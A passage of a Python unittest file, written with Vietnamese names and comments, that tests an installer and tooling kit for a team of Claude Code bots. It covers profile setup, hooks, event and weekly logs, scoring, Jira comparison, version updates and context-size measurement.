        self.assertNotIn("{{", karen)
        # model trong settings.json đã đúng: không báo thừa
        rc, ra = im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertNotIn("anh tự sửa \"model\"", ra)
        self.assertIn("giữ nguyên  hook", ra)

    def test_tat_hook(self):
        hs, home = self.ho_so("nhac_ban_moi: false\n"), self.tam / "home"
        im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertFalse((home / ".claude/settings.json").exists())
        self.assertTrue(phien_ban.file_da_cai(home, "du-an-gia").is_file())

    def test_kiem_phien_ban_ho_so(self):
        rc, ra = im_lang(cai_dat.main, ["kiem", "--ho-so", str(self.ho_so())])
        self.assertEqual(rc, 0, ra)
        self.assertIn("migrate_ho_so.py", ra)                                     # bản 0: cảnh báo
        rc, ra = im_lang(cai_dat.main, ["kiem", "--ho-so", str(self.ho_so("phien_ban_ho_so: 99\n"))])
        self.assertEqual(rc, 1)

    def test_tony_gom_bai_hoc_ngoai_repo(self):
        bh = self.tam / "du-an-gia-bai-hoc"
        bh.mkdir()
        (bh / "vision.md").write_text("| Ngày | Tình huống | Bài học | Đã thành luật ở đâu |\n|---|---|---|---|\n"
                                      "| 03/12 | brief thiếu persona | kiểm persona trước khi chốt | |\n",
                                      encoding="utf-8")
        ds = gom_bai_hoc.gom(GOC, bai_hoc=[bh])
        moi = [b for b in ds if b.nguon == str(bh / "vision.md")]
        self.assertEqual([(b.bot, b.bai_hoc) for b in moi], [("vision", "kiểm persona trước khi chốt")])


class TestSoSuKien(unittest.TestCase):
    """Luật chung 15: sổ sự kiện ở cổng duyệt, sổ tuần của Karen, Tony đọc sổ tuần."""

    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tam)

    def ghi(self, *ts: str) -> int:
        rc, _ = im_lang(ghi_su_kien.main, ["--bai-hoc", str(self.tam), *ts])
        return rc

    def test_ghi_kiem_gia_tri(self):
        self.assertEqual(self.ghi("--bot", "vision", "--viec", "v1", "--luc", "2026-12-07 09:00",
                                  "cong", "--cong", "chot-brief", "--ket-qua", "duyet-ngay"), 0)
        # không duyệt ngay mà thiếu nhãn, thiếu câu của anh
        self.assertEqual(self.ghi("--bot", "vision", "--viec", "v1", "cong", "--cong", "chot-brief",
                                  "--ket-qua", "bac"), 1)
        # bot lạ, cổng lạ
        self.assertEqual(self.ghi("--bot", "ai-do", "--viec", "v1", "cong", "--cong", "x", "--ket-qua", "bac",
                                  "--nhan", "khac", "--cau-anh", "sai"), 1)
        # câu của anh lộ email
        self.assertEqual(self.ghi("--bot", "vision", "--viec", "v1", "cong", "--cong", "chot-brief",
                                  "--ket-qua", "bac", "--nhan", "sai-nguon", "--cau-anh", "hỏi a.b" + "@congty.vn"), 1)
        self.assertEqual(self.ghi("--bot", "happy-hogan", "--viec", "v1", "do", "--chi-so", "diem-vong-1",
                                  "--gia-tri", "78"), 0)
        dong = (self.tam / "su-kien.jsonl").read_text(encoding="utf-8").splitlines()
        self.assertEqual(len(dong), 2)
        self.assertEqual(json.loads(dong[1])["gia_tri"], 78)

    def test_so_tuan_va_tony_doc(self):
        kit = self.tam / "kit"
        (kit / "bots/vision").mkdir(parents=True)
        (kit / "bots/vision/LESSONS.md").write_text(
            "| Ngày | Tình huống | Bài học | Đã thành luật ở đâu | Mã |\n|---|---|---|---|---|\n"
            "| 02/12 | PRD cũ | §16 thiếu mã | kiem_brief.py K10 | BH-007 |\n", encoding="utf-8")
        bh = self.tam / "bh"
        for ts in (
            ["--bot", "vision", "--viec", "a", "--luc", "2026-11-30 09:00", "cong", "--cong", "chot-brief",
             "--ket-qua", "sua-roi-duyet", "--nhan", "sai-nguon", "--cau-anh", "thiếu nguồn"],       # tuần trước
            ["--bot", "vision", "--viec", "a", "--luc", "2026-12-07 09:00", "cong", "--cong", "chot-brief",
             "--ket-qua", "duyet-ngay"],
            ["--bot", "vision", "--viec", "b", "--luc", "2026-12-08 09:00", "cong", "--cong", "chot-brief",
             "--ket-qua", "sua-roi-duyet", "--nhan", "thieu-buoc", "--cau-anh", "§16 lại thiếu mã",
             "--bai-hoc-ma", "BH-007"],
            ["--bot", "jarvis", "--viec", "c", "--luc", "2026-12-09 09:00", "cong", "--cong", "dieu-phoi",
             "--ket-qua", "chen-vao", "--nhan", "giao-nham", "--nhan-tu", "anh", "--cau-anh", "việc này của Pepper"],
            ["--bot", "vision", "--viec", "b", "--luc", "2026-12-09 10:00", "do", "--chi-so", "vong-validate",
             "--gia-tri", "3"],
        ):
            rc, ra = im_lang(ghi_su_kien.main, ["--bai-hoc", str(bh), *ts])
            self.assertEqual(rc, 0, ra)
        rc, ra = im_lang(so_tuan.main, ["--bai-hoc", str(bh), "--kit", str(kit), "--tuan", "2026-W50"])
        self.assertEqual(rc, 0, ra)
        f = bh / "so-tuan" / "2026-W50.md"
        noi = f.read_text(encoding="utf-8")
        self.assertIn("anh duyệt ngay 1 (50%)", noi)
        self.assertIn("Anh can thiệp 2 lần (tuần trước 1)", noi)
        self.assertIn("| vision | 2 | 1 | 1 | 0 | 0 | 50% | 0% |", noi)
        self.assertIn("| BH-007 | vision | §16 thiếu mã | kiem_brief.py K10 | 1 |", noi)
        self.assertIn("| Vòng validate mỗi PRD | 1 | 3.0 | - |", noi)
        moi, lap = gom_bai_hoc.doc_so_tuan(f)
        self.assertEqual([(b.bot, b.bai_hoc) for b in moi], [("jarvis", "việc này của Pepper")])
        self.assertEqual([o[0] for o in lap], ["BH-007"])
        self.assertIn(("jarvis", "việc này của Pepper"),
                      [(b.bot, b.bai_hoc) for b in gom_bai_hoc.gom(kit, so_tuan=[f])])

    def test_so_tuan_dong_hong(self):
        (self.tam / "su-kien.jsonl").write_text('{"luc": "2026-12-07 09:00", "bot": "vision", "loai": "do", '
                                                '"chi_so": "hoi-lai", "gia_tri": 2}\nkhông phải json\n',
                                                encoding="utf-8")
        rc, _ = im_lang(so_tuan.main, ["--bai-hoc", str(self.tam)])
        self.assertEqual(rc, 1)
        self.assertIn("Dòng sổ hỏng", (self.tam / "so-tuan" / "2026-W50.md").read_text(encoding="utf-8"))

    def test_ma_bai_hoc_khong_trung(self):
        ma = [m for p in GOC.glob("bots/*/LESSONS.md")
              for m in __import__("re").findall(r"\| (BH-\d+) \|", p.read_text(encoding="utf-8"))]
        self.assertTrue(ma)
        self.assertEqual(len(ma), len(set(ma)))
        self.assertEqual([b for b in gom_bai_hoc.gom(GOC) if not b.da_thanh_luat], [])


class TestCapNhat(unittest.TestCase):
    """Chạy kit/cap_nhat.py thật trên một bản sao repo lõi có origin giả."""

    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        nguon = self.tam / "nguon"
        shutil.copytree(GOC, nguon, ignore=shutil.ignore_patterns(".git", "__pycache__", "*.pyc", "CLAUDE.local.md"))
        git(nguon, "init", "-q", "-b", "main")
        # bỏ gitignore toàn máy: máy nào ignore CLAUDE.md, AGENTS.md thì repo giả thiếu mẫu bot
        git(nguon, "-c", f"core.excludesFile={os.devnull}", "add", "-A")
        git(nguon, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "goc")
        self.origin = self.tam / "origin.git"
        subprocess.run(["git", "clone", "-q", "--bare", str(nguon), str(self.origin)], check=True)
        self.nguon = nguon
        self.kit = self.tam / "may" / "tony_agents"
        subprocess.run(["git", "clone", "-q", str(self.origin), str(self.kit)], check=True)
        self.home = self.tam / "home"
        p0 = self.tam / "may" / "phase0"
        p0.mkdir()
        self.hs = self.tam / "may" / "local" / "da.yaml"
        self.hs.parent.mkdir()
        self.hs.write_text("# hồ sơ cũ, chưa có phiên bản\ndu_an: da\nten_hien_thi: Dự án giả\nco_prism: false\n"
                           f"thu_muc:\n  phase0: '{p0.as_posix()}'\nbot_bat:\n  vision: true\n", encoding="utf-8")

    def tearDown(self):
        shutil.rmtree(self.tam, ignore_errors=True)

    def chay(self, *ts: str) -> tuple[int, str]:
        r = subprocess.run([sys.executable, str(self.kit / "kit/cap_nhat.py"), "--ho-so", str(self.hs),
                            "--home", str(self.home), *ts], capture_output=True, text=True, encoding="utf-8")
        return r.returncode, r.stdout + r.stderr

    def phat_hanh(self, pb: str) -> None:
        log = self.nguon / "CHANGELOG.md"
        t = log.read_text(encoding="utf-8")
        i = t.index("\n## ")
        muc = (f"\n## {pb} — 04/12/2026\n\n- Vision kiểm thêm một bước.\n\n- **Hồ sơ:** không đổi.\n"
               "- **Mở chat mới:** Vision.\n- **Anh làm tay:** bật thử bước mới.\n")
        log.write_text(t[:i] + muc + t[i:], encoding="utf-8")
        (self.nguon / "VERSION").write_text(pb + "\n", encoding="utf-8")
        vision = self.nguon / "bots/vision/CLAUDE.md"
        vision.write_text(vision.read_text(encoding="utf-8") + "\nBước mới.\n", encoding="utf-8")
        git(self.nguon, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qam", pb)
        git(self.nguon, "push", "-q", str(self.origin), "main")

    def test_lan_dau_roi_ban_moi(self):
        rc, ra = self.chay()
        self.assertEqual(rc, 0, ra)
        self.assertIn("XEM TRƯỚC", ra)
        self.assertFalse(self.home.exists())
        rc, ra = self.chay("--that")
        self.assertEqual(rc, 0, ra)
        self.assertIn("Vision (da)", ra)
        self.assertIn("phien_ban_ho_so: 1", self.hs.read_text(encoding="utf-8"))  # đã migrate
        pb = phien_ban.doc_phien_ban(GOC)
        self.assertEqual(phien_ban.doc_da_cai(self.home, "da")["phien_ban"], pb)
        rc, ra = self.chay()
        self.assertIn("Đã mới nhất", ra)

        self.phat_hanh("9.1")
        cau = subprocess.run([sys.executable, str(self.kit / "kit/phien_ban.py"), "nhac", "--home", str(self.home)],
                             input=json.dumps({"cwd": str(self.tam / "may" / "phase0")}), capture_output=True,
                             text=True, encoding="utf-8").stdout
        self.assertEqual(cau, "")                     # chưa fetch: hook không gọi mạng nên chưa biết
        rc, ra = self.chay()
        self.assertIn("bản mới: 9.1", ra)
        self.assertIn("Vision kiểm thêm một bước", ra)
        self.assertIn("bots/vision (1 file)", ra)
        self.assertNotIn("Bước mới.", (self.tam / "may/phase0/CLAUDE.md").read_text(encoding="utf-8"))
        rc, ra = self.chay("--that")
        self.assertEqual(rc, 0, ra)
        self.assertIn("bật thử bước mới", ra)
        self.assertIn("Bước mới.", (self.tam / "may/phase0/CLAUDE.md").read_text(encoding="utf-8"))
        self.assertEqual(phien_ban.doc_da_cai(self.home, "da")["phien_ban"], "9.1")

    def test_repo_bi_sua_thi_dung(self):
        f = self.kit / "bots/vision/LESSONS.md"
        f.write_text(f.read_text(encoding="utf-8") + "| x | y | z | |\n", encoding="utf-8")
        rc, ra = self.chay("--that")
        self.assertEqual(rc, 1)
        self.assertIn("bots/vision/LESSONS.md", ra)
        self.assertFalse(self.home.exists())

    def test_sai_nhanh_thi_dung(self):
        git(self.kit, "switch", "-q", "-c", "thu")
        rc, ra = self.chay("--that")
        self.assertEqual(rc, 1)
        self.assertIn("switch main", ra)

    def test_hook_nhac_sau_khi_keo_ma_chua_cai(self):
        self.chay("--that")
        self.phat_hanh("9.2")
        git(self.kit, "pull", "-q", "--ff-only")       # kéo tay mà quên cài
        cau = subprocess.run([sys.executable, str(self.kit / "kit/phien_ban.py"), "nhac", "--home", str(self.home)],
                             input=json.dumps({"cwd": str(self.tam / "may" / "phase0")}), capture_output=True,
                             text=True, encoding="utf-8").stdout
        self.assertIn("repo đã có 9.2", cau)


class TestRetroLan1(unittest.TestCase):
    """Bản 1.3: các thay đổi từ retro 07/12/2026."""

    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tam)

    def test_kiem_goi(self):
        kq = {k.ma: k for k in kiem_goi.kiem((DL_RETRO / "goi-dat.md").read_text(encoding="utf-8"), "PRD-A")}
        self.assertTrue(all(k.trang_thai == kiem_goi.DAT for k in kq.values()), {m: k.chi_tiet for m, k in kq.items()})
        kq = {k.ma: k for k in kiem_goi.kiem((DL_RETRO / "goi-loi.md").read_text(encoding="utf-8"), "PRD-A")}
        for ma in ("G1", "G2", "G3", "G4", "G7"):
            self.assertEqual(kq[ma].trang_thai, kiem_goi.LOI, ma)
        for ma in ("G5", "G6"):
            self.assertEqual(kq[ma].trang_thai, kiem_goi.CANH_BAO, ma)
        self.assertIn("rồi", " ".join(kq["G3"].chi_tiet))
        self.assertEqual(im_lang(kiem_goi.main, [str(DL_RETRO / "goi-dat.md")])[0], 0)
        self.assertEqual(im_lang(kiem_goi.main, [str(DL_RETRO / "goi-loi.md")])[0], 1)

    def test_tinh_diem_muc_7_5_va_dat_co_dieu_kien(self):
        p = DL_HH / "cham/2026-12-07-viec-c/vong-1.yaml"
        kq = tinh_diem.tinh(tinh_diem.doc_yaml(p))
        self.assertTrue(kq.hop_le, kq.loi_bang)
        self.assertEqual(kq.diem["TC3"], 7.5)
        self.assertEqual(kq.ket_luan, tinh_diem.DAT_DK)
        self.assertEqual(len(kq.dieu_kien), 2)
        self.assertEqual(im_lang(tinh_diem.main, [str(p)])[0], 0)
        f = tinh_diem.ghi_so(self.tam, kq, "viec-c")
        sk = json.loads(f.read_text(encoding="utf-8").splitlines()[0])
        self.assertEqual((sk["chi_so"], sk["bot"], sk["viec"]), ("diem-vong-1", "happy-hogan", "viec-c"))
        self.assertEqual(ghi_su_kien.kiem(sk), [])
        bang = tinh_diem.doc_yaml(p)
        bang["tieu_chi"]["TC1"]["ghi_chu"] = ["a", "b", "c", "d"]           # quá 3 ghi chú mà vẫn mức 10
        self.assertTrue(any("ghi chú" in x for x in tinh_diem.tinh(bang).loi_bang))

    def test_su_kien_gia_tri_moi(self):
        sk = {"luc": "2026-12-07", "bot": "vision", "viec": "v1", "loai": "cong", "cong": "tran-vong",
              "ket_qua": "chap-nhan-duoi-nguong"}
        self.assertEqual(ghi_su_kien.kiem(sk), [])
        self.assertTrue(ghi_su_kien.kiem(dict(sk, luc="hôm nay")))
        for cs in ("cau-hoi-anh", "tu-quyet", "vong-cham"):
            self.assertEqual(ghi_su_kien.kiem({"luc": "2026-12-07 10:00", "bot": "jarvis", "viec": "v",
                                               "loai": "do", "chi_so": cs, "gia_tri": 3}), [], cs)

    def test_the_diem(self):
        rc, ra = im_lang(the_diem.main, ["--so", str(DL_RETRO / "su-kien.jsonl"), "--moc", "2026-12-07"])
        self.assertEqual(rc, 0)
        dong = {d.split("|")[1].strip(): [o.strip() for o in d.strip("|").split("|")]
                for d in ra.splitlines() if d.startswith("| ") and not d.startswith("| Chỉ số")}
        self.assertEqual(dong["duyệt ngay (%)"][1:], ["50", "100", "tốt lên"])   # tran-vong không tính
        self.assertEqual(dong["điểm chấm vòng 1 (TB)"][1:], ["70", "88", "tốt lên"])
        self.assertEqual(dong["câu hỏi lên anh / việc"][1:], ["8", "2", "tốt lên"])
        self.assertEqual(dong["bot tự quyết (%)"][1:], ["20", "75", "tốt lên"])
        self.assertEqual(dong["vòng validate (TB)"][-1], "-")
        self.assertEqual(im_lang(the_diem.main, ["--so", str(self.tam / "khong-co.jsonl"), "--moc", "2026-12-07"])[0], 2)

    def test_so_jira(self):
        rc, ra = im_lang(so_jira.main, ["--nguon", str(DL_RETRO / "jira-nguon"), "--jira", str(DL_RETRO / "jira-doc-lai")])
        self.assertEqual(rc, 1)
        self.assertIn("JIRA-01: KHỚP", ra)
        self.assertIn("JIRA-02: LỆCH", ra)
        self.assertIn("AC-101", ra)
        rc, _ = im_lang(so_jira.main, ["--nguon", str(DL_RETRO / "jira-nguon/JIRA-01.story.md"),
                                       "--jira", str(DL_RETRO / "jira-doc-lai")])
        self.assertEqual(rc, 0)                                   # JIRA-02 chỉ có trên Jira: không phải lỗi

    def test_kiem_html_moi(self):
        f = self.tam / "2026-12-07_luong-a_v1.html"
        f.write_text('<meta name="viewport" content="width=device-width"><button id="a">A</button>'
                     '<button id="a">B</button><p>Ngoài phạm vi</p><p>an@vi-du.example, b' + '@x.test</p>', encoding="utf-8")
        loi, _ = kiem_html.kiem_file(f)
        noi = " | ".join(loi)
        self.assertIn("id trùng", noi)
        self.assertIn("Chưa làm ở lát này", noi)
        self.assertNotIn("email", noi)

    def test_hop_dong_can_luong(self):
        p = self.tam / "hd.md"
        p.write_text((DL / "dum-e/hop-dong-dat.md").read_text(encoding="utf-8").replace("Không có.", ""),
                     encoding="utf-8")
        loi, _ = kiem_hop_dong.kiem(*kiem_hop_dong.doc(p))
        self.assertTrue(any("Bản đồ ảnh hưởng trống" in x for x in loi), loi)

    def test_mo_phien(self):
        hs = {"du_an": "du-an-gia", "ten_hien_thi": "Giả", "thu_muc": {"phase0": "/tmp/p0"},
              "bot_bat": {"vision": True, "jarvis": True, "bot_prism": True, "happy_hogan": True},
              "orca_bot": ["jarvis"]}
        mo, bo = mo_phien.chon_bot(hs, None)
        self.assertIn("vision", mo)
        self.assertIn("happy_hogan", mo)
        self.assertNotIn("jarvis", mo)
        self.assertNotIn("bot_prism", mo)
        lenh = mo_phien.lenh_mo("orca", hs, "vision", "PRD-A")
        self.assertEqual(lenh[:4], ["orca", "agent", "launch", "--agent"])
        self.assertIn("path:/tmp/p0", lenh)
        self.assertEqual(lenh[lenh.index("--model") + 1], "opus")
        self.assertIn("PRD-A", lenh[lenh.index("--prompt") + 1])
        chat = {"result": {"outcome": {"kind": "structured", "sessionId": "s1"}}}
        self.assertEqual(mo_phien.lenh_doi_ten("orca", chat, "Vision · PRD-A")[:5],
                         ["orca", "chat", "rename", "--session", "s1"])
        tm = {"outcome": {"kind": "terminal", "handle": "t9"}}
        self.assertEqual(mo_phien.lenh_doi_ten("orca", tm, "X")[:4], ["orca", "terminal", "rename", "--terminal"])
        self.assertIsNone(mo_phien.lenh_doi_ten("orca", {}, "X"))

    def test_nhac_phien_nen_va_model_lech(self):
        bot = (self.tam / "du-an-vision").resolve()
        sau = bot / "con"
        sau.mkdir(parents=True)
        d = {"model_theo_thu_muc": {self.tam.resolve().as_posix(): "sonnet", bot.as_posix(): "opus"}}
        self.assertTrue(any("nén" in c for c in phien_ban.nhac_phien(d, sau, "compact", "")))
        cau = phien_ban.nhac_phien(d, sau, "startup", "claude-sonnet-5-5")
        self.assertTrue(any("/model opus" in c for c in cau), cau)           # thư mục sâu nhất thắng
        self.assertEqual(phien_ban.nhac_phien(d, sau, "startup", "claude-opus-5-5[1m]"), [])
        self.assertTrue(phien_ban.model_khop("fable", "claude-fable-5-2"))

    def test_doi_bot_va_quyen_jarvis(self):
        hs = {"du_an": "du-an-gia", "ten_hien_thi": "Giả", "thu_muc": {"phase0": "/tmp/p0"},
              "bot_bat": {"vision": True, "jarvis": True}, "orca_bot": ["jarvis"]}
        bang = cai_dat.sinh_doi_bot(hs)
        self.assertIn("| Vision |", bang)
        self.assertIn("--to bot:Jarvis", bang)
        self.assertNotIn("Karen", bang)
        self.assertIn("không kho nào", cai_dat.mo_ta_quyen_jarvis(hs))
        hs["quyen_jarvis"] = {"push": ["kho-a"], "tu_chon_viec_tiep": True}
        q = cai_dat.mo_ta_quyen_jarvis(hs)
        self.assertIn("`kho-a`", q)
        self.assertIn("được.", q)

    def test_mau_ho_so_co_quyen_jarvis(self):
        hs = cai_dat.doc_ho_so(GOC / "profiles/_mau/ho-so-du-an.yaml")
        self.assertIn("quyen_jarvis", hs)
        self.assertEqual(cai_dat.chon_model(hs, "jarvis")[0], "opus")



if __name__ == "__main__":
    unittest.main()


kiem_noi_phien = nap("kiem_noi_phien", GOC / "skills/ban-giao-bot/scripts/kiem_noi_phien.py")
do_ngu_canh = nap("do_ngu_canh", GOC / "kit/do_ngu_canh.py")
gon_trang_thai = nap("gon_trang_thai", GOC / "kit/gon_trang_thai.py")


class TestKit14NgheCanh(unittest.TestCase):
    """Kit 1.4 (anh chốt 08/12/2026): nối phiên, hồ sơ cắt, skill theo thư mục bot, đo phần nạp đầu phiên."""

    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tam)
        self.home = self.tam / "home"
        p0 = self.tam / "phase0"
        p0.mkdir()
        self.hs = self.tam / "ho-so" / "du-an-gia.yaml"
        self.hs.parent.mkdir()
        self.hs.write_text(
            "du_an: du-an-gia\nten_hien_thi: Dự án giả\nco_prism: false\n"
            f"thu_muc:\n  phase0: '{p0.as_posix()}'\n"
            "jira:\n  jql_quet: 'project = KEY'\n"
            "bot_bat:\n  vision: true\n  karen: true\n  happy_hogan: true\n  jarvis: true\n"
            "orca_bot: [jarvis]\n", encoding="utf-8")

    def cai(self):
        rc, ra = im_lang(cai_dat.main, ["cai", "--ho-so", str(self.hs), "--home", str(self.home), "--that"])
        self.assertEqual(rc, 0, ra)
        return ra

    def test_go_skill_toan_may_cu_chi_khi_co_dau_kit(self):
        cu, cua_anh = self.home / ".claude/skills/karen-ghi-so", self.home / ".claude/skills/vision-viet-brief"
        for d in (cu, cua_anh):
            d.mkdir(parents=True)
            (d / "SKILL.md").write_text("---\nname: x\ndescription: y\n---\n", encoding="utf-8")
        (cu / cai_dat.DAU_SKILL).write_text("kit cũ", encoding="utf-8")
        ra = self.cai()
        self.assertFalse(cu.exists())                                          # bản kit cũ toàn máy: gỡ
        self.assertTrue(cua_anh.exists())                                      # không có dấu kit: không đụng
        self.assertIn("gỡ skill", ra)
        self.assertTrue((self.tam / "du-an-gia-karen-giu-so/.claude/skills/karen-ghi-so/SKILL.md").is_file())

    def test_ho_so_cat_ngan_hon_va_dung_khoi(self):
        self.cai()
        goc = self.home / ".claude/tony-agents/du-an-gia/ho-so"
        hh = (goc / "happy-hogan-giam-khao.yaml").read_text(encoding="utf-8")
        self.assertNotIn("jql_quet", hh)
        self.assertIn("Hồ sơ gốc:", hh)
        hs = cai_dat.doc_ho_so(GOC / "profiles/_mau/ho-so-du-an.yaml")
        mau = (GOC / "profiles/_mau/ho-so-du-an.yaml").read_text(encoding="utf-8")
        for bot in ("dum_e", "karen", "happy_hogan", "pepper_potts", "jarvis", "friday"):
            self.assertLess(len(cai_dat.sinh_ho_so_bot(hs, bot, self.hs)), len(mau) * 0.6, bot)
        self.assertNotIn("thu_muc.phase0", str(cai_dat.cat_ho_so(hs, "friday")))
        self.assertNotIn("phase0", cai_dat.cat_ho_so(hs, "friday").get("thu_muc", {}))

    def test_moi_mau_claude_tro_ho_so_cat_va_co_nhom_phien(self):
        for bot in ("vision", "foreign-minister", "karen-giu-so", "happy-hogan-giam-khao", "dum-e-prototype-builder",
                    "friday", "pepper-potts", "jarvis", "bot-prism"):
            noi = (GOC / "bots" / bot / "CLAUDE.md").read_text(encoding="utf-8")
            self.assertIn("{{HO_SO_BOT}}", noi, bot)
            if bot != "bot-prism":
                self.assertIn("## Phiên của em", noi, bot)
                self.assertRegex(noi, r"Nhóm [ABC] \(luật chung 18\)", bot)
        for f in list(GOC.glob("bots/*/mau-trang-thai.md")) + [GOC / "skills/ban-giao-bot/mau-trang-thai.md"]:
            self.assertIn("## Nối phiên", f.read_text(encoding="utf-8"), f)

    def test_kiem_noi_phien(self):
        mau = (GOC / "bots/karen-giu-so/mau-trang-thai.md").read_text(encoding="utf-8")
        self.assertTrue(kiem_noi_phien.kiem(mau))                              # mẫu còn chỗ trống: chưa đạt
        self.assertEqual(kiem_noi_phien.kiem("# x\n\n## Lô\n"), ["không có khối '## Nối phiên'"])
        du = mau
        for t in kiem_noi_phien.TRUONG:
            du = re.sub(rf"(- {re.escape(t)}:).*", rf"\1 đã điền", du)
        self.assertEqual(kiem_noi_phien.kiem(du), [])
        f = self.tam / "TRANG-THAI.md"
        f.write_text(du, encoding="utf-8")
        rc, ra = im_lang(kiem_noi_phien.main, [str(f)])
        self.assertEqual(rc, 0, ra)

    def test_ban_giao_bot_gon_va_loai_phieu_tach_ra(self):
        skill = (GOC / "skills/ban-giao-bot/SKILL.md").read_text(encoding="utf-8")
        self.assertLess(len(skill), 14000)
        self.assertIn("loai-phieu.md", skill)
        self.assertIn("## 8. Sổ sự kiện", skill)                               # luật chung 15 trỏ mục 8
        self.assertIn("Tìm bot nhận", skill)                                    # ma trận trỏ mục này
        loai = (GOC / "skills/ban-giao-bot/loai-phieu.md").read_text(encoding="utf-8")
        for y in ("soat-quyet-dinh", "Phiếu chấm", "`dieu-phoi`", "ghi-so"):
            self.assertIn(y, loai)

    def test_nhac_khi_ho_so_sua_sau_lan_cai(self):
        self.cai()
        f = phien_ban.file_da_cai(self.home, "du-an-gia")
        d = json.loads(f.read_text(encoding="utf-8"))
        self.assertEqual(phien_ban.nhac_ho_so(d, f), [])
        import os
        t = f.stat().st_mtime + 60
        os.utime(self.hs, (t, t))
        self.assertIn("bản cắt hồ sơ", phien_ban.nhac_ho_so(d, f)[0])
        self.assertIn("bản cắt hồ sơ", phien_ban.nhac(self.home, self.tam / "phase0"))

    def test_nhac_sau_khi_nen_nhac_noi_phien(self):
        cau = phien_ban.nhac_phien({}, self.tam, "compact", "")
        self.assertIn("Nối phiên", cau[0])

    def test_do_ngu_canh(self):
        self.cai()
        rc, ra = im_lang(do_ngu_canh.main, ["--ho-so", str(self.hs), "--home", str(self.home), "--chi-tiet"])
        self.assertEqual(rc, 0, ra)
        for ten in ("Vision", "Karen · Giữ sổ", "Happy Hogan · Giám khảo", "luat-chung.md", "happy-hogan-giam-khao.yaml"):
            self.assertIn(ten, ra)
        r = do_ngu_canh.do_bot(cai_dat.doc_ho_so(self.hs), "karen", self.home)
        self.assertEqual(r["so_skill"], 1 + len(cai_dat.skill_rieng("karen")))   # ban-giao-bot + skill của Karen
        # thư mục cha có CLAUDE.md thì cũng bị tính (Claude Code tự nạp)
        (self.tam / "CLAUDE.md").write_text("x" * 100000, encoding="utf-8")
        rc, ra = im_lang(do_ngu_canh.main, ["--ho-so", str(self.hs), "--home", str(self.home), "--bot", "karen"])
        self.assertEqual(rc, 1, ra)
        self.assertIn("VƯỢT", ra)

    def test_do_ngu_canh_khong_theo_duong_dan_may(self):
        """Kit 1.16.1: máy đường dẫn dài và ngắn phải ra cùng số đo, và bot còn khoảng dư để thêm chữ."""
        def do_o(goc: Path) -> dict[str, int]:
            kit = goc / "kit-loi"
            shutil.copytree(GOC, kit, ignore=shutil.ignore_patterns(".git", "__pycache__", "tests"))
            p0, home, hs_f = goc / "phase0", goc / "home", goc / "ho-so" / "du-an-gia.yaml"
            p0.mkdir()
            hs_f.parent.mkdir()
            hs_f.write_text(self.hs.read_text(encoding="utf-8").replace((self.tam / "phase0").as_posix(), p0.as_posix()),
                            encoding="utf-8")
            ma = ("import sys; from pathlib import Path; sys.path.insert(0, sys.argv[1]); import cai_dat, do_ngu_canh as d; "
                  "hs, home = Path(sys.argv[2]), Path(sys.argv[3]); "
                  "assert cai_dat.main(['cai', '--ho-so', str(hs), '--home', str(home), '--that']) == 0; "
                  "h = cai_dat.doc_ho_so(hs); print('KQ', *[f\"{b}={d.do_bot(h, b, home, hs)['ky_tu_nap']}\" "
                  "for b in ('vision', 'jarvis', 'karen', 'happy_hogan')])")
            r = subprocess.run([sys.executable, "-c", ma, str(kit / "kit"), str(hs_f), str(home)], capture_output=True,
                               text=True, encoding="utf-8", env={**os.environ, "PYTHONIOENCODING": "utf-8"})
            self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
            dong = next(d for d in r.stdout.splitlines() if d.startswith("KQ "))
            return {k: int(v) for k, v in (x.split("=") for x in dong.split()[1:])}

        ngan, dai = self.tam / "a", self.tam / "thu-muc-nguoi-dung" / "Desktop-cong-viec" / "du-an-ten-kha-dai"
        ngan.mkdir()
        dai.mkdir(parents=True)
        so_ngan, so_dai = do_o(ngan), do_o(dai)
        self.assertEqual(so_ngan, so_dai)
        tran = do_ngu_canh.NGAN_SACH_LOI * do_ngu_canh.KY_TU_MOI_TOKEN
        for bot, so in so_ngan.items():
            self.assertLessEqual(so, tran, bot)

    def _viec_mo_va_dong(self, hs: dict) -> None:
        viec_j = cai_dat.thu_muc_bot(hs, "jarvis") / "viec"
        for ten, chu in (("2026-12-01-cu", "Đóng lúc 2026-12-02 10:00\n"), ("2026-12-20-mo", "## Xong khi\n\n- [ ] Còn\n")):
            (viec_j / ten).mkdir(parents=True)
            (viec_j / ten / "KE-HOACH.md").write_text(chu, encoding="utf-8")

    def test_do_ngu_canh_chi_tinh_viec_mo_va_vai_import(self):
        """Kit 1.17: việc đã đóng không tính; CLAUDE.md của dự án nạp vai bằng @import thì vẫn tính luật chung."""
        self.cai()
        hs = cai_dat.doc_ho_so(self.hs)
        self._viec_mo_va_dong(hs)
        for ten in ("2026-12-01-cu", "2026-12-20-mo"):
            bg = cai_dat.thu_muc_ban_giao(hs) / ten
            bg.mkdir(parents=True)
            (bg / "TRANG-THAI.md").write_text("x\n", encoding="utf-8")
        for bot in ("jarvis", "vision"):
            file = [str(p) for p, _ in do_ngu_canh.do_bot(hs, bot, self.home, self.hs)["file"]]
            self.assertTrue(any("2026-12-20-mo" in f for f in file), bot)
            self.assertFalse(any("2026-12-01-cu" in f for f in file), bot)
        p0 = self.tam / "phase0"
        (p0 / "CLAUDE.md").rename(p0 / "CLAUDE.tony-agents-moi.md")
        (p0 / "CLAUDE.md").write_text("# Dự án\n\nVai: @CLAUDE.tony-agents-moi.md\n", encoding="utf-8")
        ten_file = {p.name for p, _ in do_ngu_canh.do_bot(hs, "vision", self.home, self.hs)["file"]}
        self.assertLessEqual({"luat-chung.md", "ma-tran-doi-bot.md", "CLAUDE.tony-agents-moi.md"}, ten_file)

    def test_gon_trang_thai(self):
        """Kit 1.17: chuyển dòng của việc đã đóng, không mất dòng nào, không đụng việc mở, Nối phiên, mục chờ anh."""
        self.cai()
        hs = cai_dat.doc_ho_so(self.hs)
        self._viec_mo_va_dong(hs)
        hom_nay = datetime.now().date()
